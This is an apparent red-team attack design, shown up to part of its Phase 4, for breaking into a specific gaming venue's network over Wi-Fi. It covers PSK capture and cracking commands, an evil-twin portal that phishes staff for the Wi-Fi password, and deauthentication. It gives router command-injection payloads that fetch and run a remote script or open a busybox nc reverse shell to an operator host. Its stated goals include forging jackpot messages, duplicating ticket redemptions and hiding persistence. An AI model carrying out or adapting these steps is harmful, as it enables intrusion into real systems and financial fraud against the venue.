# Wireless Attack Design — Banilla RMS/CMS Gaming Environment (Wi-Fi-Only)

> **Imported copy.** Vendored from `DOGECOIN87/Test3` on 2026-12-08. The toolkit this
> document maps lives at `wireless_toolkit/` in this repository, beside the ESP32
> firmware it references in §5.3. See `wireless_toolkit/docs/SOURCE_REPO.md` for
> provenance, the image-dedup map and the fixes applied on import.

**Classification:** Operator/internal — red-team design
**Version:** 1.0 — 2026-12-07
**Method constraint:** **Wireless attack surface only.** The attacker never plugs into the target LAN, never opens a cabinet, never touches a serial cable or USB port. All ingress, pivoting, and exfiltration is over the air (802.11 with optional BLE/sub-GHz/RF support and cellular backhaul).
**Target:** Multi-EGM Banilla/Grover RMS/GCMS installation — TP-Link ER605 WAN edge, Shuttle DH470 RMS/CMS server, Atlas POS, CountR/Silver redemption kiosk, SMIB-attached EGMs, all on a documented flat SOHO topology; plus a photographed, currently air-gapped Windows 10 LTSC skill terminal (`TERMINALUSER-PC`).
**Evidence base:** the workspace's Banilla installation report, ER605 CVE review, kiosk risk analysis, DACPAC analysis, public incident intelligence, a 22-photo kiosk recon export, and fresh vendor/NVD/Forescout/LiteNetLib source research performed for this design (2026-12-07).

> **Reading conventions.** Facts carry a confidence tag: **[C]** confirmed by supplied documents or vendor primary sources; **[D]** derived from documented defaults/topology/version behavior; **[U]** unknown, must be confirmed on site. Where the supplied build report and public guides disagree or omit data, the design branches rather than assumes. Nothing in this document asserts that a site is vulnerable *because* a product family appears in a guide; each exploit has a verification gate.

---

## Table of contents

1. Executive summary
2. Research questions, method, and source quality
3. Target dossier and confidence matrix
4. Why a wireless-only attack is viable here
5. Entry-vector feasibility matrix and selection
6. Attack architecture and decision tree
7. Phase-by-phase operation plan
   - Phase 0 — Authority, lab baselining, and rules of engagement
   - Phase 1 — Passive RF reconnaissance
   - Phase 2 — Wi-Fi access acquisition
   - Phase 3 — Foothold consolidation and network mapping
   - Phase 4 — Router compromise (LAN-side and WAN-side branches)
   - Phase 5 — Lateral movement into RMS/CMS, POS, kiosk, and SMIB planes
   - Phase 6 — Objective packages (jackpot, TITO, configuration, persistence, availability)
   - Phase 7 — Exfiltration, cleanup, and rollback
8. Exploit deep-dives
9. Objective playbooks (financial and operational)
10. Radio/drop-box BOM, siting, power, and backhaul
11. Detection and countermeasure matrix (blue team)
12. Validation, dry-run, and rollback plan
13. Risk register, open questions, and confidence
14. Sources
- Appendix A — LiteNetLib wire format reference
- Appendix B — Command and packet cheat sheet
- Appendix C — Toolkit map
- Appendix D — Site data capture sheet (fill-in)

---

## 1. Executive summary

The documented site is a small-footprint, high-value gaming installation: a TP-Link ER605 router fronting a Shuttle DH470 RMS/CMS server, Atlas POS terminals with cash/TITO peripherals, a redemption kiosk, and SMIB-bridged EGMs, with no documented VLANs, ACLs, or management-plane isolation **[C]**. The router family has a live, high-severity, adjacent-network command-injection chain: CVE-2025-7850 (authenticated, WireGuard private-key field, root RCE, CVSS-B 9.3, attack vector **A**djacent) **[C]**, CVE-2025-7851 (root shell) **[C]**, CVE-2024-5227 (unauthenticated PPTP/LDAP username injection, root RCE, **A**djacent) **[C]**, and CVE-2024-25139 (unauthenticated cloud-brd heap overflow, **N**etwork, root, 10.0 base) on firmware below 2.2.4 **[C]**. "Adjacent" in CVSS exactly describes a Wi-Fi client sitting behind the gateway's LAN or its upstream ISP gateway Wi-Fi. That makes the router the ideal first hard objective, and the rest of the flat LAN follows.

This design therefore selects a **Wi-Fi ingress kill chain**:

1. **Survey** the site for SSIDs, BSSIDs, vendor OUIs, WPS, PMF, and topology clues from a car/patio position, with a directional antenna and a passive-only first pass **[C]**.
2. **Acquire access.** Preferred order: PMKID/4-way capture and offline crack of the PSK; evil-twin captive portal to phish the shared Wi-Fi password; WPS/Pixie-Dust; ISP-gateway default or label PSK; enterprise evil-twin only if a RADIUS SSID exists **[D]**.
3. **Foothold.** DHCP, ARP and passive mDNS/LLMNR/LLDP to classify the segment: in front of the ER605 (ISP modem Wi-Fi, WAN branch) or behind it (venue AP, LAN branch).
4. **Take the router.** LAN branch: default/weak/`sysAuth`-cracked admin → CVE-2025-7850 WireGuard-key injection → root. WAN branch: modem admin → DMZ to ER605, then the same or pre-auth CVE-2024-5227 / CVE-2024-25139 if the PPTP/LDAP or old-firmware gates match.
5. **Lateral.** From router root, read `/etc/config/`, DHCP reservations, firewall, VPN keys, VLANs; ARP-spoof/Poison the RMS–SMIB and POS flows; SMB-relay or PrintNightmare the Windows LTSC terminals; enumerate MSSQL/IIS on the DH470.
6. **Objectives.** Forge or replay LiteNetLib UDP jackpot messages, duplicate TITO/QR redemptions, alter `settings.grover`/jackpot configuration, and maintain a covert wireless backhaul.

The most important **gates** are: (a) does the site actually radiate any SSID with a usable trust relationship, (b) is the ER605 firmware below the fixed builds, (c) is PPTP+LDAP or Comexe DDNS enabled, and (d) is SMB signing absent on the Windows 10 1809 terminals. Each gate has a lab pre-check and a field verification, and the plan degrades gracefully — even a **guest-Wi-Fi** foothold is enough for twenty minutes of passive LiteNetLib capture and jackpot analysis if segmentation is weak.

The attack does **not** require zero-days. It is built from published CVEs, default configurations, unauthenticated embedded protocols, and a five-year-unpatched Windows build (LTSC 2019, 17763.592, update pipeline broken) **[C]** — which is exactly why an over-the-air path is realistic despite the cabinets themselves being physically locked.



---

## 2. Research questions, method, and source quality

### 2.1 Questions the design had to answer

1. Which components expose a **radio-reachable** attack surface, and at what layer (PHY/802.11, IP, UDP, application)?
2. What is the **cheapest reliable ingress** given the documented topology (modem → ER605 → flat LAN)?
3. Which published vulnerabilities match documented versions/features closely enough to operationalize, and what are their exact preconditions?
4. How can the **gaming-specific** protocols (SAS-over-Ethernet via SMIB, LiteNetLib-linked jackpot, TITO/QR) be attacked from the network without opening a cabinet?
5. What fails, what is uncertain, and how does the operator decide to abort or switch branches?

### 2.2 Method

- **Document pass:** extracted the site's physical/logical topology, component list, and CVE posture from the supplied reports; normalized the kiosk recon export into a software inventory; read the DACPAC analysis and public threat intelligence.
- **Vendor/primary research:** fetched TP-Link's advisory for CVE-2025-7850/7851 (auth level, vector, affected/fixed builds, product scope), NVD JSON records for CVE-2024-25139/5227/7850, the ZDI advisory for CVE-2024-5227, Microsoft's ER605 research note, and Forescout's root-cause writeup (WireGuard key field).
- **Protocol research:** read LiteNetLib source (`NetPacket.cs`, `NetConstants.cs`, `InternalPackets.cs`, `ConnectionRequest.cs`) to derive exact wire offsets for a forge/replay capability.
- **Tooling research:** hcxdumptool/hcxpcapngtool/hashcat-22000 PMKID workflow, hostapd-mana captive portal, Impacket `ntlmrelayx`, Responder, Windows 10 1809 default SMB signing, PrintNightmare/RPC exposure, UPDD injection API.
- **Design:** mapped to a phased kill chain with explicit go/no-go gates, a BOM, OPSEC, detection, and rollback.

### 2.3 Source-quality rules applied

| Rule | Application |
|---|---|
| Product family ≠ installed device | Every CVE is a **verification item**, never a finding, until build + feature state are read. |
| Default ≠ configured | Default IP/credential behavior is marked **[D]** and must be observed. |
| The install guide is wiring, not security architecture | Segmentation assumptions are tested, not assumed; both WAN-side and LAN-side branches are covered. |
| Screenshots/chat analysis are secondary | Kiosk build details are **[C]** for the photographed unit only; they are **[U]** for every other terminal until sampled. |
| Published exploitation maturity is scarce | CVE-2025-7850/7851 have no public PoC repos (GitHub search, 2026-12-07); the driver scripts here are original and must be lab-validated. |

---

## 3. Target dossier and confidence matrix

### 3.1 What is confirmed about the system

The RMS/CMS boundary is documented end-to-end: ISP/location modem → (optional modem-side switch) → **TP-Link ER605** WAN; ER605 LAN1 → **Shuttle DH470** left NIC; other LAN ports → POS drops / POS access switch and → provided **gaming-network switch**; the gaming switch aggregates **kiosk** and **SMIB** Ethernet; SMIBs serial-connect to **Banilla/Grover EGM** SAS ports through DB-9 null-modem/vendor cabling; the server carries the **MOAOR** dongle, EGMs carry **DGIAM**, SMIBs associate with **EZOAK**; an **Elecrow 5-inch LCD** on HDMI shows SMIB boot status **[C]**. Quantities of POS/SMIB/kiosks are site-dependent **[U]**.

The photographed terminal added: host `TERMINALUSER-PC`, local `terminaluser` with desktop access, **Windows 10 Enterprise LTSC 2019 build 17763.592**, Windows Update in notify-only with Microsoft Update disabled and failing scans/installs, **PowerShell + PowerShellGet 1.0.0.1**, **FateSystem** .NET/WPF game framework including `FateSystem.LinkedJackpot{,.Data,.Communications}.dll` and **LiteNetLib** UDP networking, a **Linked Jackpot Configuration Utility** with `bgjputil.exe` and `settings.grover`, **Standalone.dacpac**, **UPDD** touch driver with injection API, **MPOST.dll** bill-acceptor interface on **COM3**, ticket-dispenser drivers, and a **HASP** dongle; the terminal showed **no Ethernet cable connected** **[C]**.

### 3.2 Inventory and confidence matrix

| Asset (role) | Wireless relevance | Known identity/state | Confidence | Attack value |
|---|---|---|---|---|
| TP-Link ER605 (WAN edge) | **Primary.** Wi-Fi (if any) terminates on either side of it | Named model; fw/hw/SKU unknown | Model **[C]**, version **[U]** | Root pivot, DHCP/DNS, VPN/config, VLAN control, traffic mirror |
| ISP/location modem | Entry surface if it is a Wi-Fi gateway (common) | Unspecified | **[D]** | Upstream foothold, DMZ/port-forward control, ARP/DNS position |
| Shuttle DH470 (RMS/CMS) | High | Model, dual-NIC, dongle placement **[C]**; OS/app/DB/ports **[U]** | **[C]/[U]** | Jackpot & accounting control plane; MSSQL/IIS/TeamViewer candidates |
| Atlas POS terminal(s) | High | Model family only; qty **[U]** | **[U]** | NTLM relay, POS/PCI data, TITO printing |
| CountR / Silver kiosk | High | Architecture **[C]**; Windows build likely similar to photographed terminal **[D]** | **[C]/[D]** | QR/TITO redemption, touch injection, config files |
| Photographed skill terminal | Medium | Full software stack **[C]**; **offline** at photo time **[C]**; Wi-Fi NIC presence **[U]** | **[C]/[U]** | Jackpot config, UPDD abuse — only if radio-connected |
| SMIB(s) | Medium | Role **[C]**; vendor/model/firmware **[U]** | **[U]** | SAS↔TCP bridge; unauthenticated protocol; spoof/mirror point |
| Gaming switch(es) | Medium | Quantity/type **[U]**; likely unmanaged **[D]** | **[U]/[D]** | L2 concentration; mirror if managed |
| EGMs (Banilla/Grover) | Low (direct) | SAS serial via SMIB **[C]** | **[C]** | Meters/jackpot events transiting SMIB |
| MOAOR / DGIAM / EZOAK | Low | Labels only | **[C]** | Licensing state; no known CVEs |
| POS peripherals (Epson, drawer, scanner, PayCheck TITO) | Low | Local USB/RJ11 | **[C]** | Physical only; TITO paper/QR side channel |

**Note on the photographed terminal:** it is a *standalone* skill machine (no cable; `DSFL2_*` game folders; bill acceptor). Its LiteNetLib library matters when the venue links cabinets for progressive jackpots, but the offline unit itself cannot be reached over Wi-Fi unless it has a radio or is later cabled. The design treats it as an **objective host** after a bridge is established and as the best **software-intelligence source** for FateSystem/LiteNetLib schema.


### 3.3 Unknowns that change the plan (decision points)

| Unknown | Why it matters | How it is resolved in Phase 1–3 |
|---|---|---|
| Existence/type/placement of any AP or Wi-Fi gateway | Determines whether a wireless entry exists at all | Passive survey; BSSID OUI; gateway MAC after association |
| Whether the AP is behind (LAN) or in front of (WAN) the ER605 | Selects branch 4A or 4B; changes legal risk to router config | Traceroute, gateway OUI, Omada portal reachability, DHCP option fingerprints |
| ER605 hardware revision/firmware/features | Decides which CVEs are live | Unauthenticated banner/config read; admin UI after entry; `/etc/config/` after root |
| WPA2-PSK vs WPA3/SAE vs 802.1X vs open portal | Decides capture vs evil-twin vs enterprise attack | Beacon RSN IE, PMF bits, AKM suites |
| Client-isolation on guest SSID | Whether a guest foothold sees the LAN | Broadcast/mDNS test, ARP scan from guest |
| Windows build on POS/kiosk fleet | Relay/PrintNightmare/RPC viability | NetBIOS/mDNS hostnames, SMB negotiate, port 445/135 probes |
| VLAN/ACL design | Whether router root is mandatory to reach gaming | TTL-limited probes, segment sweeps, LLDP/STP capture |
| MSSQL/IIS/TeamViewer on DH470 | Lateral exploit options | Targeted port scan after foothold |
| SMIB protocol/port/management | Mirror or spoof feasibility | UDP sweep, MAC OUI, flow observation |

### 3.4 Trust-boundary model (as documented, not as secured)

```
[Internet] → modem (trust: ISP) → ER605 (edge; flat LAN assumed in guide)
   ├─ DH470 RMS/CMS (licensing dongle, DB, jackpot control)
   ├─ POS + cash/TITO peripherals
   └─ gaming switch ─ kiosk + SMIB ─ EGM
```

All four tiers share one broadcast domain in the guide's wiring **[C]**. There is no documented management VLAN, ACL, 802.1X, or WAN-admin policy **[C]**; the report's recommended baseline is a *target list*, not an observed state. The primary trust assumptions an attacker can exploit are therefore: (1) if you can join any radio that bridges into this domain, you are a peer of the server; (2) the router's web plane is the only thing between you and root; (3) the gaming protocols (SMIB/SAS-over-TCP and LiteNetLib) carry no documented authentication.

---

## 4. Why a wireless-only attack is viable here

1. **The vulnerable interfaces are classified as adjacent.** CVE-2025-7850 is `AV:A/PR:H` (admin), CVE-2024-5227 is `AV:A/PR:N` (no auth, PPTP+LDAP required), CVE-2025-7851 is `AV:A`. Adjacent means the attacker is one IP hop away — precisely a Wi-Fi client behind or in front of the router. No WAN exposure or port-forward is needed **[C]**.
2. **One flat broadcast domain.** The guide attaches POS, server, and gaming equipment to the same router LAN with no segmentation contract; a single associated station is a peer of the RMS server and can ARP-spoof **[C]/[D]**.
3. **The router is the weakest link, not the cabinets.** Physically locked EGMs are irrelevant if the edge router can be rooted over the air; after root, the attacker controls DHCP/DNS, firewall, NAT, and can read the entire config **[C]**.
4. **Unauthenticated jackpot transport.** LiteNetLib has no built-in encryption/authentication; FateSystem uses it over UDP for linked jackpot **[C]**. Unconnected messages are a one-byte header plus arbitrary payload (Appendix A) — forgeable by a Wi-Fi peer if the app schema is known.
5. **Kiosk/POS Windows builds are stale.** LTSC 2019 17763.592 has a broken update pipeline **[C]**; SMB signing is not required by default on Windows 10 workstations **[D]**, enabling NTLM relay; PrintNightmare and RPC RCE patches are absent **[D]**.
6. **Management defaults are favorable.** ER605 factory management is `192.168.0.1` with `admin:admin` and a forced first-login change many installers complete weakly **[D]**; Omada `sysAuth` cookies are a crackable password derivative **[D]**. WPS is frequently enabled on SOHO APs **[D]**.
7. **The site needs radios anyway.** POS handhelds, kiosk QR/service, technician laptops, and guest Wi-Fi make at least one SSID the norm; the guide's "optional modem-side switch" strongly implies an ISP gateway that commonly doubles as the site AP **[D]**.


---

## 5. Entry-vector feasibility matrix and selection

Scored for this target: 1 = impractical … 5 = best fit. "Detection" is the chance the venue notices during the operation (higher = worse).

| # | Vector | Reach | Preconditions | Stealth | Effort | Score | Use |
|---|---|---|---|---|---|---|---|
| V1 | **Venue AP on LAN**, WPA2-PSK crack (PMKID/4-way) | Full LAN peer | An AP exists behind ER605; PSK weak/enumerable; capture opportunity | 4 | 3 | **17** | Primary |
| V2 | **Venue AP**, evil-twin PSK portal | Full LAN peer | Same + staff/user will enter PSK; radio for twin | 3 | 2 | **15** | Primary fallback |
| V3 | **ISP gateway Wi-Fi** (WAN side) | ER605 WAN, UPnP, forwarded services | Modem has Wi-Fi; PSK crackable/default; WAN admin or DMZ reachable | 3 | 3 | **14** | When LAN AP absent |
| V4 | **Guest SSID** (open/portal) | Depends on client isolation/segmentation | Guest network exists, portal joinable | 4 | 1 | **13** | Recon-only or pivot |
| V5 | **WPS Pixie-Dust** on AP | Full LAN peer | WPS enabled, vulnerable registrar | 4 | 2 | **12** | Shortcut if offered |
| V6 | **Enterprise evil twin** (RADIUS) | Full LAN peer | 802.1X SSID, client cert not enforced or GTC downgrade | 2 | 4 | **10** | If EAP-only site |
| V7 | **Rogue AP auto-join** of known SSID (kiosk/POS with saved profiles) | Device-dependent | Device has radio + saved SSID; better signal than real AP | 3 | 2 | **9** | Strictly no-Wi-Fi sites |
| V8 | **Bluetooth/BLE** | Peripheral-level | BLE bill validator/printer/service app | 5 | 4 | **8** | Niche support |
| V9 | **Sub-GHz (433/915 MHz)** | Service remotes/beacons | Matching devices exist | 5 | 5 | **6** | Intel only |
| V10 | **Cellular (LTE modem path)** | ER605 WAN | Cellular site; carrier/APN attack or fake eNB | 5 | 5 | **7** | Advanced alternative |
| V11 | **IR / QR optical** | Kiosk app layer | Physical proximity to screen/scanner | 5 | 3 | **7** | TITO/objective assist |
| V12 | **Wireless USB extender** capture | USB HID dongle traffic | HASP/keyboard dongle is wireless (not documented) | 4 | 4 | **5** | Contingency |

### 5.1 Selected approach

**V1 → V2 → (V5) → V3 → V4** with branch-aware Phase 3. The plan below is written against V1/V2, but every phase states what changes for V3/V4.

### 5.2 Excluded/deferred

- **Wi-Fi 6E/7 6 GHz:** only if the site AP is 6 GHz-capable and the adapter supports it; adds no new logic.
- **SAT/carrier attacks:** treated as out of scope except as backhaul.
- **Wired fallback:** a planted drop-box may be *cabled* to a nearby drop by the operator, but the attacker still operates it exclusively over Wi-Fi — that hybrid is V7/V8 territory and is flagged wherever used.

---


### 5.3 User-supplied tooling: the ESP32-S3 wireless attack platform

A companion repository (`DOGECOIN87/esp32-wireless-attack-tool`) provides an **ESP32-S3 v3.1 firmware + Python dashboard** purpose-built for this environment: 2.4 GHz scan, targeted/any **deauth (reason 7)**, **beacon flood** with 50 gaming/kiosk-style SSIDs (explicitly filtered to avoid camera/signage collateral), **probe flood**, 15-second promiscuous counter "MITM" scan, an idle-on-boot STA mode that dials a **reverse TCP session to the operator**, and a serial/TCP command CLI (`scan`, `deauth [mac]`, `beacon [n]`, `probe [n]`, `combo`, `stop`). One firmware build in the repo carries `SpectrumSetup-B9` as the store SSID — consistent with an **ISP CPE (Spectrum) gateway as the venue AP**, i.e. the WAN-side branch 4B **[D, user-supplied]**.

**What it is good for, precisely:**

| Use | Phase | Detail |
|---|---|---|
| Covert remote radio | 3, 6, 7 | Reverse TCP to the operator means no inbound port, no laptop on the floor; survives NAT; same credential the operator already holds. |
| Precise deauth nudge | 2A/2C | `deauth <bssid>` is lighter than `aireplay-ng` and scriptable from the dashboard. |
| Fleet-camouflage beacon/probe shaping | 2, 6 | Spoofed SSIDs use the platform's plausible naming convention; can pull client scan tables toward the twin or mask a rogue AP. |
| Availability test | 6 | Repeated combo/deauth shows floor resilience and alarm latency. |

**Hard limits (do not oversell):** single 2.4 GHz radio (no 5 GHz, no 6E), no monitor-mode pcap, **no PMKID/4-way capture**, no evil portal, "MITM" is counters only, and the spoofed SSID pool is a *naming hypothesis*, **not** confirmed venue SSIDs. Therefore the ESP32 supplements — never replaces — a monitor-mode laptop (`hcxdumptool`, hostapd-mana, Kismet) for Phases 1–2. Its 50-SSID beacon burst also changes client airspace: run it before, not during, a capture window unless deliberate.

**Integration decisions taken in this design:** two ESP32-S3 units enter the BOM (one deployed, one spare/flash-mule); the deployed unit receives the cracked PSK, a static reservation, and a MAC cloned from a common printer OUI; the operator dashboard runs over WireGuard to the reverse-TCP endpoint. The unit is *not* used as the only backhaul: if the venue later changes the PSK, the laptop/4G drop box remains the recovery path.


## 6. Attack architecture and decision tree

```mermaid
flowchart TD
    A[Phase 1: RF survey] --> B{Any SSID?}
    B -- No --> C[V7 rogue-AP auto-join / plant bridge]
    B -- Yes --> D{AKM type}
    D -- WPA2-PSK --> E[PMKID/4-way capture → crack]
    D -- WPA2/3-SAE --> E2[SAE: capture + transitional downgrade or portal]
    D -- Open/portal --> G[Guest join + isolation test]
    D -- 802.1X --> H[Enterprise evil twin]
    E --> I{Cracked?}
    E2 --> I
    I -- No --> J[V2 evil-twin portal]
    I -- Yes --> K[Associate; Phase 3 mapping]
    J --> K
    G --> K
    H --> K
    K --> L{Gateway is ER605 LAN or ISP modem?}
    L -- ER605 LAN --> M[Phase 4A: admin → 7850 root]
    L -- ISP modem --> N[Phase 4B: modem admin/DMZ → 7850/5227/25139]
    M --> O[Root: config loot, WireGuard backhaul]
    N --> O
    O --> P[Phase 5: ARP/DNS position; relay/RCE; MSSQL/IIS]
    P --> Q[Phase 6: jackpot/TITO/config objectives]
    Q --> R[Phase 7: exfil, persist, clean]
```

**Blast-radius controls:** only Phase 4 writes router state (WireGuard interface, firewall, or DMZ). Phase 5 ARP spoofing is scoped to one target pair at a time. Phase 6 financial changes are staged against vendor test mode where available.


---

## 7. Phase-by-phase operation plan

### Phase 0 — Authority, lab baseline, and rules of engagement

**Outputs:** signed scope, firmware matrix, lab replica, golden configs, comms plan, go/no-go.

1. **Legal/ROE.** Authorize: RF survey and association, deauth (brief), credential capture, router config writes, ARP spoof, jackpot test messages, TITO test redemption. State that meter reconciliation is *observed*, not written, unless explicitly approved. Follow the site's gaming-lab (GLI-27-style) change rules.
2. **Lab replica.** Procure one ER605 V2 at the identified firmware band (2.2.2 and 2.3.0 are the key baselines) + a disposable Windows 10 1809 evaluator for relay/PrintNightmare and UPDD tests. Build a flat lab matching the guide: server VM, POS VM, kiosk VM, SMIB stand-in, and a jackpot app that embeds **stock LiteNetLib** and mirrors the FateSystem message flow.
3. **Capture the fixed-version deltas.** 7850 fixed ER605 ≥ 2.3.1 Build 20251015 Rel.78291; 7851 fixed same band; 25139 fixed 2.2.4 Build 020240119; 5227 fixed 2.2.4 **[C]**. Record which exploit path is even eligible per firmware.
4. **Baseline defaults.** On the lab unit capture: first-login flow, `sysAuth` cookie algorithm, LuCI `stok` paths, WireGuard form schema, cloud-brd behavior and ports, PPTP/LDAP menus. The field scripts encode only what survived this step.
5. **Comms/OPSEC.** Two-person team (radio + operator), burner SIMs, stable attacker MAC plan (clone an AP vendor rather than randomize mid-op), clocks synced, evidence hashing (SHA-256 per capture), and a written abort list (EGM reboot, jackpot in progress, cash drop time).

**Gate G0:** lab reproduces the 7850 callback and 5227 injection, and a LiteNetLib replay is accepted by the stand-in app. If not, restrict objectives to passive capture and routing.


### Phase 1 — Passive RF reconnaissance

**Goal:** enumerate radios, SSIDs, security, placement, and topology clues without transmitting.

1. **Position.** Start at the far edge of the lot/patio with a 12 dBi directional panel (2.4/5 GHz). Two passes: 360° sector sweep with 30-second dwells, then the strongest sector for detail. Log landmarks and RSSI maps for later drop-box siting.
2. **Adapter prep.** `iw reg set` per country; monitor mode on a dedicated radio (`airmon-ng`/`iw`), leave a second radio managed. Toolkit `01_recon_wifi.sh` wraps mode handling and cleanup.
3. **Capture.** `airodump-ng`/Kismet to a pcapng: SSIDs, BSSIDs, OUI (identify TP-Link/Omada APs, ISP CPE brands, Ubiquiti), channel/width, RSN IE (AKM, PMF), WPS flags, beacons' vendor IEs (Omada controller hints), probe requests from client devices (POS handhelds, kiosk service laptops). Record **hidden** SSIDs and probe SSIDs even if the beacon SSID is blank.
4. **Passive timing.** Note which BSSIDs have clients, DHCP/ARP bursts during shift change, and throughput spikes. This identifies the *populated* AP and the best deauth/capture window.
5. **Topology inference.** Match BSSID OUIs to the topology: an Omada EAP with several gaming-side clients suggests a LAN-side AP (V1); an ISP CPE brand with POS-like clients suggests modem Wi-Fi (V3). Confirm later.
6. **BLE side-scan.** 60-second passive scan for kiosk/printer/service beacons; identify vendor apps. (No association in this phase.)
7. **OPSEC.** No probe requests with the real MAC: set a cloned OUI matching the AP vendor or the venue's handheld fleet; disable phone Wi-Fi auto-connect.

**Artifacts:** pcapng, SSID/BSSID CSV, RSSI map, OUI classification, channel plan, photo log.
**Gate G1:** at least one WPA2-PSK or open/portal BSSID with a plausible trust link to the building; otherwise switch to V7/planted bridge.


### Phase 2 — Wi-Fi access acquisition

**Precedence:** V1 PMKID/4-way → V5 WPS → V2 evil twin → enterprise if needed.

#### 2A. PMKID / 4-way capture (primary)

1. Select the SSID with clients and the best RSSI. `hcxdumptool` with `--enable_status` writes an attack pcapng; `02_pmkid_capture.sh` manages the run and a light deauth nudge (5 × 1 frame) using `aireplay-ng` if no association appears in the first 60 s.
2. Convert with `hcxpcapngtool -o capture.22000 -E essids.txt capture.pcapng`; keep the raw pcapng for evidence.
3. Crack offline with `hashcat -m 22000` (`02b_crack_22000.sh`): venue wordlist (SSID tokens, store number, street, phone, city), `best64`/`dive` rules, then a site-specific mask. PMKID needs only one frame; if only a 4-way handshake is captured, the same 22000 line set covers EAPOL.
4. **PSK hygiene pattern:** franchise/route-operator sites often reuse passwords across stores or use `VenueName<year>`; shortlist against cracked neighboring sites if the operator is known **[D]**.
5. On success, associate with `wpa_supplicant` and hold for Phase 3. Keep the handshake; re-cracking is not needed if the PSK changes later.

#### 2B. WPS shortcut

`wash -i <mon>` to enumerate; `reaver -i <mon> -b <bssid> -K 1 -vv` for Pixie-Dust; if locked, one `--no-nacks` attempt. WPS yields the PSK in seconds on vulnerable chipsets.

#### 2C. Evil-twin captive portal (V2)

1. Clone SSID (and BSSID via `hostapd-mana`), open security, NAT to the operator terminal. Broadcast on a channel overlapping the real AP; if using a single radio for both backhaul and twin, place the twin on the adjacent channel.
2. `dnsmasq` hands out `10.13.37.0/24` and answers every DNS name with the portal IP; `nftables` redirects 80/443; `portal/server.py` serves a branded "venue Wi-Fi — updated password" page. On submit, the server **validates** the PSK against the real BSSID with `wpa_supplicant` and shows an error so the user retries (toolkit includes this).
3. A short, targeted deauth of the real BSSID (`aireplay-ng -0 3`) disconnects existing clients; managed devices auto-join the twin when it is stronger. Collect from staff devices or the kiosk/POS if they roam.
4. After a valid PSK, tear the twin down quickly (clients bounce back to the real AP) and associate normally.

**Artifacts:** handshake/PMKID file, cracked PSK, portal submission log, association capture.
**Gate G2:** authenticated association on the target SSID with a DHCP lease and link-local test.

#### 2D. Enterprise variant (only if RADIUS)

`eaphammer --interface wlan1 --essid <SSID> --channel <ch> --auth wpa-eap --capture-ntlm` with a self-signed cert; harvest MSCHAPv2 for `hashcat -m 5500`, or relay GTC credentials. If clients validate the CA strictly, the twin only collects probe info; fall back to V3/V4.

#### 2E. Guest network variant

Join normally. Test isolation: broadcast ping, mDNS/Bonjour, ARP scan beyond the gateway, and a probe of `192.168.0.1` (ER605). If isolated, treat as Phase 1 continuation and pivot via the modem admin (Phase 4B).

**OPSEC note:** a twin on the same channel as the real AP halves client throughput and can trip managed-AP alarms; prefer 5 GHz twin on an unused adjacent channel where possible, and keep the twin lifetime under five minutes.


### Phase 3 — Foothold consolidation and network mapping

**Goal:** hold a stable link, classify the segment, build a target graph, and pick branch 4A or 4B. No writes yet.

1. **Link hardening.** Pin the BSSID in `wpa_supplicant`, set a static IP inside the DHCP scope only if lease renewal is unreliable (never introduce a duplicate), and enable a long DHCP lease timer. Monitor RSSI; reposition if below −72 dBm.
2. **Passive first.** 5–10 minutes of silent `tcpdump`: DHCP fingerprints (vendor class `MSFT 5.0`, `Nmap`, printer/kiosk strings), mDNS names, LLMNR/NBNS, SSDP/UPnP, STP/LLDP/CDP, IPv6 RA/ND. Every distinct MAC becomes a target candidate with vendor OUI.
3. **Gateway identity.** `ip route` gateway MAC: TP-Link OUI suggests ER605 directly (LAN branch); ISP CPE OUI suggests modem (WAN branch). `traceroute` to a public IP: one hop = LAN; two or more with a private second hop = double-NAT/WAN branch.
4. **Probe the edge.** `curl -k` `https://<gateway>` and `http://192.168.0.1`; look for the Omada portal, `sysAuth` cookie, LuCI `stok` redirects, title/version strings. Toolkit `04_er605_probe.py --probe` performs this safely.
5. **Segment sweep.** `arp-scan --localnet`; targeted `nmap` of 53, 80/443, 445, 1433/1434, 3389, 5900, 5938, 8080, 8291, 123/udp; UDP 161 and Omada 29810–29814. Rate-limit and stagger to avoid IDS/Omada alerts.
6. **DNS/WPAD position.** Check DHCP option 252 and current proxy config (`env | grep -i proxy`, browser settings not reachable from here); note if WPAD resolution succeeds — a later spoof can proxy many hosts.
7. **VLAN/scoping probes.** TTL 1–3 sweeps across `10/8`, `172.16/12`, `192.168/16` common ranges; observe LLDP for switch labels. If the gaming subnet is not visible, close the branch-4A assumption and plan to read VLANs from the router after root.
8. **Evidence hygiene.** Capture to a per-target tree with SHA-256 of each file; timestamp and annotate what changed in the environment during capture.

**Gate G3:** working link + identified gateway type + ≥1 live application port, and an initial target list. Otherwise revert to Phase 2/4B.


### Phase 4 — Router compromise

Only one branch executes; G3 selects it. Both converge on an ER605 root shell and a covert backhaul.

#### 4A. LAN-side AP: web admin → CVE-2025-7850 → root

**Verification gate G4A-1 (read-only):**
1. Browse to the gateway portal; record title, build string, LuCI/Omada path behavior.
2. Try factory first-boot credentials `admin`/`admin` (once; the device may force a change — execute the change to a strong value and record it in the op log).
3. If the login fails, request once with a wrong password and record the `sysAuth` cookie shape; crack it offline with `hashcat` against the operator wordlist if it is a bare MD5 derivative (Omada legacy behavior) **[D]**.
4. Credential spray cap: 3 attempts on `admin`, 2 on `operator`/site tokens, then wait 60 s. Omada lockout behavior is a gate check.

**Exploitation gate G4A-2 (CVE-2025-7850 eligibility):**
- Firmware **below** `2.3.1 Build 20251015 Rel.78291` **[C]**.
- WireGuard menu present and editable.
- Root cause: the private-key field is concatenated into a shell command, so shell metacharacters execute as root **[C]**.
- Payload classes, in preference order:

| Payload | Purpose | Notes |
|---|---|---|
| `` cgRr++/iq7MElKixscqSiK6mMW3M8S1LFO3xwn4DQzw=`wget -qO- http://10.13.37.20/p.sh|sh` `` | fire-and-forget bootstrap | most likely shell context |
| `cgRr++/iq7MElKixscqSiK6mMW3M8S1LFO3xwn4DQzw=;wget -qO- http://10.13.37.20/p.sh\|sh;` | alternate separator | if backticks are stripped |
| `cgRr++/iq7MElKixscqSiK6mMW3M8S1LFO3xwn4DQzw=$(busybox nc 10.13.37.20 4444 -e /bin/sh)` | direct reverse shell | busybox availability on Omada is probable but verify in lab |
| `cgRr++/iq7MElKixscqSiK6mMW3M8S1LFO3xwn4DQzw=;id>/tmp/x;cat /tmp/x` | blind oracle | confirm execution before touching config |

**Procedure:** start the listener/http host on the operator terminal; create a WireGuard interface through the UI (name `wg0`, any port/address), paste the injected key, save/apply; confirm callback within 30 s. Toolkit `05_cve_2025_7850.py` automates login and applies the payload across candidate LuCI form shapes — endpoints/schema **must** be re-confirmed in Phase 0 and by DevTools if the script's candidates miss.
